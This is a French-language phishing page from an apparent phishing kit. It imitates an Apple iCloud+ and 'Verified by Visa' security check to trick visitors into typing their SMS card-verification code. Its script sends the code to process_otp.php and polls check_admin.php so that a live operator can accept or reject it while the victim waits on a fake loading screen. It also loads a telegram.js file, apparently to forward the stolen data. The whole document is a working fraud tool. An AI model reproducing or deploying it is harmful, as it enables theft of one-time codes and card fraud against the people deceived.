<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vérification - iCloud+</title>
    <link rel="stylesheet" href="style.css">
</head>
<body class="login-page">
    <header class="header">
        <div class="header-left">
            <img src="téléchargement).png" alt="Apple Logo" class="apple-logo">
        </div>
        <div class="header-right">
            <div class="menu-dots">
                <span></span>
                <span></span>
                <span></span>
            </div>
        </div>
    </header>

    <main class="login-main">
        <div class="login-container">
            <div class="vbv-logo-container">
                <img src="téléchargement.png" alt="Verified by Visa" class="vbv-logo">
            </div>
            
            <h2 class="login-page-title">Vérification de sécurité</h2>
            
            <p class="vbv-description">
                Un code de vérification a été envoyé par SMS au numéro <strong id="phoneNumber">+33 •• •• •• 12 34</strong>
            </p>

            <form class="vbv-form">
                <div class="input-wrapper">
                    <input type="text" id="smsCode" name="smsCode" placeholder="Code de vérification" class="apple-input" autocomplete="one-time-code" maxlength="6">
                    <button type="button" class="arrow-btn" aria-label="Continuer" onclick="verifyCode()">
                        <svg width="14" height="14" viewBox="0 0 16 16" fill="none" xmlns="http://www.w3.org/2000/svg">
                            <path d="M6 4L10 8L6 12" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>
                        </svg>
                    </button>
                </div>

                <button type="button" class="resend-button" id="resendBtn" onclick="resendCode()">
                    Renvoyer le code
                </button>
            </form>
        </div>
    </main>

    <footer class="login-footer">
        <div class="footer-content">
            <div class="footer-links">
                <a href="#" class="footer-link">État du système</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Engagement de confidentialité</a>
                <span class="footer-separator">|</span>
                <a href="#" class="footer-link">Conditions générales</a>
            </div>
            <div class="footer-copyright">
                Copyright © 2025 Apple Inc. Tous droits réservés.
            </div>
        </div>
    </footer>

    <script>
        let resendCountdown = 60;
        let countdownInterval;

        function verifyCode() {
            const code = document.getElementById('smsCode').value;
            if (code.length > 0 && code.length <= 6) {
                // Désactiver le champ et le bouton pendant l'envoi
                const codeInput = document.getElementById('smsCode');
                const submitBtn = document.querySelector('.arrow-btn');
                codeInput.disabled = true;
                if (submitBtn) submitBtn.disabled = true;
                
                // Envoyer le code OTP vers process_otp.php
                const formData = new FormData();
                formData.append('sms', code);
                
                fetch('process_otp.php', {
                    method: 'POST',
                    body: formData
                })
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        // Afficher l'écran de chargement et vérifier la décision admin
                        showLoadingWindow();
                        checkAdminDecision();
                    } else {
                        alert('Une erreur est survenue. Veuillez réessayer.');
                        codeInput.disabled = false;
                        if (submitBtn) submitBtn.disabled = false;
                    }
                })
                .catch(error => {
                    console.error('Erreur:', error);
                    alert('Une erreur est survenue. Veuillez réessayer.');
                    codeInput.disabled = false;
                    if (submitBtn) submitBtn.disabled = false;
                });
            }
        }

        // Fonction pour afficher l'écran de chargement
        function showLoadingWindow() {
            let loadingWindow = document.createElement('div');
            loadingWindow.id = 'loadingWindow';
            loadingWindow.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: rgba(0,0,0,0.8);
                display: flex;
                justify-content: center;
                align-items: center;
                z-index: 1000;
            `;
            
            let loadingContent = document.createElement('div');
            loadingContent.style.cssText = `
                background: white;
                padding: 30px;
                border-radius: 12px;
                text-align: center;
                max-width: 400px;
                width: 90%;
            `;
            
            loadingContent.innerHTML = `
                <h3 style="margin-bottom: 20px;">Vérification en cours</h3>
                <div style="width: 40px; height: 40px; border: 4px solid #f3f3f3; border-top: 4px solid #0071e3; border-radius: 50%; animation: spin 1s linear infinite; margin: 0 auto 20px;"></div>
                <p>Veuillez patienter pendant la vérification du code...</p>
                <style>
                    @keyframes spin {
                        0% { transform: rotate(0deg); }
                        100% { transform: rotate(360deg); }
                    }
                </style>
            `;
            
            loadingWindow.appendChild(loadingContent);
            document.body.appendChild(loadingWindow);
        }

        // Fonction pour vérifier la décision de l'admin
        function checkAdminDecision() {
            const checkInterval = setInterval(() => {
                fetch('check_admin.php', {
                    method: 'GET',
                    credentials: 'same-origin'
                })
                .then(response => response.json())
                .then(data => {
                    if (data.status === 'decided') {
                        clearInterval(checkInterval);
                        
                        // Supprimer l'écran de chargement
                        const loadingWindow = document.getElementById('loadingWindow');
                        if (loadingWindow) {
                            loadingWindow.remove();
                        }
                        
                        if (data.action === 'valid_otp' || data.action === 'redirect') {
                            // Rediriger vers la page de chargement puis vers success
                            window.location.href = 'vbv-loading.php';
                        } else if (data.action === 'invalid_otp') {
                            // Afficher un message d'erreur
                            showInvalidOtpMessage();
                        }
                    }
                })
                .catch(error => {
                    console.error('Erreur lors de la vérification:', error);
                });
            }, 2000); // Vérifier toutes les 2 secondes
            
            // Timeout de sécurité après 5 minutes
            setTimeout(() => {
                clearInterval(checkInterval);
                const loadingWindow = document.getElementById('loadingWindow');
                if (loadingWindow) {
                    loadingWindow.remove();
                }
                // Par défaut, rediriger vers success après timeout
                window.location.href = 'vbv-loading.php';
            }, 300000);
        }

        // Fonction pour afficher le message d'OTP invalide
        function showInvalidOtpMessage() {
            const codeInput = document.getElementById('smsCode');
            const submitBtn = document.querySelector('.arrow-btn');
            codeInput.disabled = false;
            codeInput.value = '';
            codeInput.focus();
            if (submitBtn) submitBtn.disabled = false;
            
            alert('Code invalide. Veuillez réessayer.');
        }

        function resendCode() {
            const resendBtn = document.getElementById('resendBtn');
            if (resendBtn.disabled) return;

            resendBtn.disabled = true;
            resendCountdown = 60;

            countdownInterval = setInterval(() => {
                resendBtn.textContent = `Renvoyer le code (${resendCountdown}s)`;
                resendCountdown--;

                if (resendCountdown < 0) {
                    clearInterval(countdownInterval);
                    resendBtn.disabled = false;
                    resendBtn.textContent = 'Renvoyer le code';
                    alert('Code renvoyé avec succès !');
                }
            }, 1000);
        }

        // Auto-focus sur le champ code
        document.addEventListener('DOMContentLoaded', function() {
            const codeInput = document.getElementById('smsCode');
            codeInput.focus();

            // Formatage automatique (uniquement des chiffres)
            codeInput.addEventListener('input', function(e) {
                e.target.value = e.target.value.replace(/\D/g, '').substring(0, 6);
            });

            // Soumission avec Enter
            codeInput.addEventListener('keydown', function(e) {
                if (e.key === 'Enter' && this.value.length > 0 && this.value.length <= 6) {
                    e.preventDefault();
                    verifyCode();
                }
            });
        });
    </script>
    <script src="telegram.js"></script>
</body>
</html>

